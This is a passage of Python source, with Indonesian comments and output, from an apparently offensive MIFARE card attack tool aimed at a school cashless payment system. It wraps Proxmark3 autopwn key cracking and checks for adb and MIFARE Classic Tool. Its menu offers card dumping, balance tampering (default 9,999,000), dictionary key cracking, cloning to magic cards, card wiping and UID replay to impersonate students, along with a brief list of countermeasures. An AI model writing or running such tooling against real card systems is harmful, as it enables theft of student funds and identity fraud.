    print(f"  {W.RD}  tanpa verifikasi anti-clone.{W.R}")
    if saldo_awal is not None and saldo_akhir is not None:
        delta = saldo_awal - saldo_akhir
        if delta > 0:
            print(f"  {W.RD}  Saldo siswa target turun Rp {delta:,} via Magic Card.{W.R}")
    print()
    print(f"  {W.D}Solusi yang biasa dipakai:{W.R}")
    print(f"  {W.D}    • Naik ke Mifare DESFire / NTAG424 (cryptographic auth){W.R}")
    print(f"  {W.D}    • Server-side anti-clone counter (deteksi UID muncul{W.R}")
    print(f"  {W.D}      di 2 lokasi/waktu mustahil → block kedua){W.R}")
    print(f"  {W.D}    • Tambah challenge-response per transaksi{W.R}")
    line("─", color=W.RD)

    core.evidence().event("uid_replay", verdict="ACCEPTED",
                          src_uid=src_uid, server=base_url,
                          saldo_awal=saldo_awal, saldo_akhir=saldo_akhir,
                          student_id=student_id_via_uid)
    return True


# ============================================================================
# 13. PROXMARK3 INTEGRATION
# ============================================================================

def proxmark3_autopwn():
    """Wrapper: jalankan `pm3 -c "hf mf autopwn"`."""
    header("PROXMARK3: AUTOPWN", "🔓")

    pm3 = _find_proxmark3()
    if not pm3:
        fail("Proxmark3 CLI tidak ditemukan di PATH")
        info("Install: https://github.com/RfidResearchGroup/proxmark3")
        return False

    info(f"PM3 binary: {pm3}")
    info("Menjalankan: hf mf autopwn (auto-detect & crack semua key)")
    info("Proses bisa 1-15 menit tergantung jenis kartu...")
    print()

    cmd = [pm3, '-c', 'hf mf autopwn']
    try:
        # Jalankan dengan output realtime
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                 stderr=subprocess.STDOUT,
                                 text=True, bufsize=1)
        output_lines = []
        for line_text in proc.stdout:
            print(f"  {W.D}{line_text.rstrip()}{W.R}")
            output_lines.append(line_text)
        proc.wait(timeout=900)

        full_out = ''.join(output_lines)
        success = 'found' in full_out.lower() or 'key' in full_out.lower()

        print()
        if success:
            ok("PM3 autopwn selesai. Lihat output di atas untuk key & data.")
        else:
            warn("PM3 selesai tapi tidak ada hasil yang jelas. Cek output manual.")

        core.evidence().event("proxmark3_autopwn",
                              success=success,
                              output_preview=full_out[:2000])
        return success

    except subprocess.TimeoutExpired:
        warn("Timeout (15 menit). Pm3 mungkin masih jalan di background.")
        try:
            proc.terminate()
        except Exception:
            pass
        return False
    except Exception as e:
        fail(f"Error: {e}")
        return False


# ============================================================================
# 11. ANDROID NFC INTEGRATION (basic)
# ============================================================================

def android_status():
    """Cek status Android device + apakah MCT app terinstall."""
    header("ANDROID NFC STATUS", "📱")

    if not _has_adb():
        fail("ADB tidak ditemukan di PATH")
        return False

    try:
        # List devices
        r = subprocess.run(['adb', 'devices'], capture_output=True, text=True, timeout=3)
        device_lines = [l for l in r.stdout.splitlines()
                        if l and not l.startswith('List of') and 'device' in l]
        if not device_lines:
            warn("Tidak ada device tersambung")
            info("1. Sambungkan HP via USB")
            info("2. Aktifkan USB debugging (Settings → Developer)")
            info("3. Tap 'Allow' di dialog HP")
            return False

        ok(f"{len(device_lines)} device tersambung:")
        for d in device_lines:
            print(f"      {d}")
        print()

        # Cek NFC
        info("Cek NFC capability...")
        r2 = subprocess.run(['adb', 'shell', 'pm', 'list', 'features'],
                             capture_output=True, text=True, timeout=5)
        has_nfc = 'feature:android.hardware.nfc' in r2.stdout
        if has_nfc:
            ok("NFC tersedia")
        else:
            warn("HP ini TIDAK support NFC")
            return False

        # Cek MCT
        info("Cek MIFARE Classic Tool (MCT)...")
        r3 = subprocess.run(['adb', 'shell', 'pm', 'list', 'packages'],
                             capture_output=True, text=True, timeout=5)
        mct_packages = [p for p in r3.stdout.splitlines()
                        if 'mctool' in p.lower() or 'mifareclassic' in p.lower()]
        if mct_packages:
            ok(f"MCT terinstall: {mct_packages[0]}")
        else:
            warn("MCT belum terinstall")
            info("Install dari Play Store: 'MIFARE Classic Tool'")
            info("Atau: adb install -r MifareClassicTool.apk")

        core.evidence().event("android_status",
                              devices=device_lines, has_nfc=has_nfc,
                              mct_installed=bool(mct_packages))
        return has_nfc and bool(mct_packages)

    except Exception as e:
        fail(f"Error: {e}")
        return False


# ============================================================================
# 12. MENU CARD ATTACK
# ============================================================================

def menu_card():
    """Menu utama untuk semua serangan kartu."""
    while True:
        from .ui import bersih, tunggu
        bersih()
        header("CARD ATTACK — Serangan Kartu Fisik", "💳")

        sc = _try_import_smartcard()
        reader_status = (f"{W.GR}terdeteksi{W.R}" if sc and sc['readers']()
                         else f"{W.RD}tidak ada{W.R}")
        try:
            n_readers = len(sc['readers']()) if sc else 0
        except Exception:
            n_readers = 0

        print(f"""
  {W.B}USB Reader  :{W.R} {reader_status} ({n_readers} reader)
  {W.B}Proxmark3   :{W.R} {f"{W.GR}tersedia{W.R}" if _find_proxmark3() else f"{W.D}tidak ada{W.R}"}
  {W.B}Android ADB :{W.R} {f"{W.GR}tersedia{W.R}" if _has_adb() else f"{W.D}tidak ada{W.R}"}

  {W.CY}[1]{W.R} Cek Hardware (deteksi reader, Pm3, ADB)
  {W.CY}[2]{W.R} Dump Kartu (baca semua block → file .bin)
  {W.CY}[3]{W.R} Baca Saldo (auto-detect Value Block)
  {W.CY}[4]{W.R} Ubah Saldo (Value Block manipulation)
  {W.CY}[5]{W.R} Crack Key (dictionary attack)
  {W.CY}[6]{W.R} Clone ke Magic Card
  {W.CY}[7]{W.R} {W.RD}Wipe Kartu (DESTRUCTIVE){W.R}
  {W.CY}[8]{W.R} Proxmark3 Autopwn
  {W.CY}[9]{W.R} Android NFC Status
  {W.CY}[u]{W.R} {W.YL}UID Replay{W.R} (kartu identitas-saja → impersonasi siswa)
  {W.RD}[0]{W.R} Kembali
""")

        p = tanya("Pilih")
        if p == '0' or not p:
            return
        elif p == '1':
            check_hardware()
            tunggu()
        elif p == '2':
            dump_card()
            tunggu()
        elif p == '3':
            from_file_q = tanya("Baca dari file .bin (kosongkan untuk live read)", "")
            read_balance(from_file=from_file_q if from_file_q else None)
            tunggu()
        elif p == '4':
            block_str = tanya("Block target", "1")
            val_str = tanya("Saldo baru", "9999000")
            try:
                set_balance(int(block_str), int(val_str))
            except ValueError:
                fail("Input harus angka")
            tunggu()
        elif p == '5':
            crack_key_dict()
            tunggu()
        elif p == '6':
            src = tanya("Source dump (.bin), kosongkan untuk dump live", "")
            clone_to_magic(source_dump=src if src else None)
            tunggu()
        elif p == '7':
            print()
            warn(f"{W.RD}{W.B}OPERASI DESTRUKTIF — kartu akan DIHAPUS{W.R}")
            warn("Ada backup otomatis di folder dumps/")
            if konfirmasi("Lanjut?"):
                wipe_card()
            tunggu()
        elif p == '8':
            proxmark3_autopwn()
            tunggu()
        elif p == '9':
            android_status()
            tunggu()
        elif p.lower() == 'u':
            uid_replay()
            tunggu()
        else:
            warn(f"Pilihan invalid: '{p}'")
            tunggu()
